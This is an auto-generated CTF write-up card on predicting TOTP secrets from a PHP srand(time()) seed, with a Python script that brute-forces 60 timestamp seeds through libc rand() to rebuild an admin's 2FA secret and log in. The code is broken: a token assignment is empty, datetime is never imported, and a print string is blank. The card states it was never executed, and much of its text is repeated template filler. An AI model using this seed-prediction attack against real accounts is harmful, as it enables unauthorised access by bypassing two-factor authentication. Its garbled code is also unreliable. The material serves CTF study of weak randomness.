# CTF Web - Auth & Access Control Attacks - TOTP Recovery via PHP srand(time()) Seed Weakness (TUM CTF 2016)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B2F4D792C80A1EE7`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-and-access.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#totp-recovery-via-php-srandtime-seed-weakness-tum-ctf-2016
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

TOTP implementations seeded with srand(time()) during registration produce predictable secrets when the registration timestamp is known or can be narrowed.

## Concept

Apply the documented TOTP Recovery via PHP srand(time()) Seed Weakness (TUM CTF 2016) technique when a challenge shows the same pattern.

## Objective

Apply the documented TOTP Recovery via PHP srand(time()) Seed Weakness (TUM CTF 2016) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- TOTP implementations seeded with srand(time()) during registration produce predictable secrets when the registration timestamp is known or can be narrowed.
- TOTP Recovery via PHP srand(time()) Seed Weakness (TUM CTF 2016)

## Tools

python

## Phases

### analysis: Recognize TOTP Recovery via PHP srand(time()) Seed Weakness (TUM CTF 2016)

TOTP implementations seeded with srand(time()) during registration produce predictable secrets when the registration timestamp is known or can be narrowed.

### exploitation: TOTP Recovery via PHP srand(time()) Seed Weakness (TUM CTF 2016)

Apply the documented totp recovery via php srand(time()) seed weakness (tum ctf 2016) technique with challenge-specific parameters and inspect the result.

```python
import pyotp
import time
import ctypes

# If admin registered at 2015-11-28 21:21:XX (seconds unknown)
# PHP srand(time()) seeds the PRNG with Unix timestamp
# Only 60 possible seeds to try (one per second in the minute)

base_time = int(datetime.datetime(2015, 11, 28, 21, 21, 0).timestamp())

for second in range(60):
    seed = base_time + second
    # Replicate PHP's rand() sequence after srand(seed)
    libc = ctypes.CDLL("libc.so.6")
    libc.srand(seed)

    # Generate the same secret the server generated
    charset = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
    secret = ""
    for _ in range(16):
        secret += charset[libc.rand() % len(charset)]

    # Generate current TOTP and try login
    totp = pyotp.TOTP(secret)
    token = 
    if try_login("admin", token):
        print(f"Found seed: {seed}, secret: ")
        break
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-and-access.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#totp-recovery-via-php-srandtime-seed-weakness-tum-ctf-2016

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
